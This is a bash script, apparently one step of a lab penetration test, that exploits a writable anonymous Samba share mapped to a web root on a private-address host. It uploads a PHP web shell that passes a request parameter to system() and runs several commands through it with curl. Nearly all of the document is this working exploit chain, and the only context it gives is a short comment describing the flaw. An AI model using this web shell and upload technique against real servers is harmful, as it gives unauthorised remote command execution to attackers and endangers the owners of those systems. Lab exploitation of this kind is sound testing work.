#!/bin/bash
# Kali: the Samba "public" share is writable and maps to the web root, so an unauthenticated client can
# drop a PHP file into /var/www/html and run commands through it. This is a configuration flaw rather than a
# CVE, and it is run as its own step so the result can be reported on its own.
set -u
T=192.168.56.20
D=/tmp/p2w
mkdir -p $D; rm -f $D/*

echo "=== 2.webroot start ==="
echo "--- the share as an anonymous client sees it"
smbclient -L $T -N 2>&1 | head -12

echo "--- write a php file into the public share"
cat > $D/ms3lab.php <<'PHP'
<?php
if (isset($_GET['c'])) { echo "MS3LAB-OK\n"; system($_GET['c']); }
?>
PHP
smbclient -N "//$T/public" -c "put $D/ms3lab.php ms3lab.php" 2>&1 | tail -6

echo "--- request it and run three commands through it"
for c in "id" "hostname" "uname -a"; do
  echo "command: $c"
  curl -s -m 10 "http://$T/ms3lab.php?c=$(printf %s "$c" | sed 's/ /%20/g')" | head -6
  echo
done

echo "--- proof the file is really on the target"
smbclient -N "//$T/public" -c "ls ms3lab.php" 2>&1 | tail -4
echo "=== END 2.webroot ==="
